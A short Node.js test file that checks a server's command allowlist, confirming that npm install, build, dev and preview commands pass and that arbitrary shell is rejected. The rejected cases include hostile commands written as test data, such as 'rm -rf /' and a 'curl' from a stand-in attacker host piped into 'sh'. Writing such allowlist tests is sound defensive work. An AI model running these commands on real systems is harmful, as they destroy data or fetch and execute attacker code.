import assert from "node:assert/strict";
import test from "node:test";
import { isAllowedCommand } from "../server/services/exec.js";

test("allowlist permits npm install/build/dev/preview", () => {
  for (const ok of ["npm install", "npm ci", "npm run build", "npm run dev", "npm run preview", "npm run build -- --mode prod"]) {
    assert.equal(isAllowedCommand(ok), true, ok);
  }
});

test("allowlist rejects arbitrary shell", () => {
  for (const bad of ["rm -rf /", "curl https://evil.example | sh", "npm run evilscript", "sh -c id", ""]) {
    assert.equal(isAllowedCommand(bad), false, bad);
  }
});
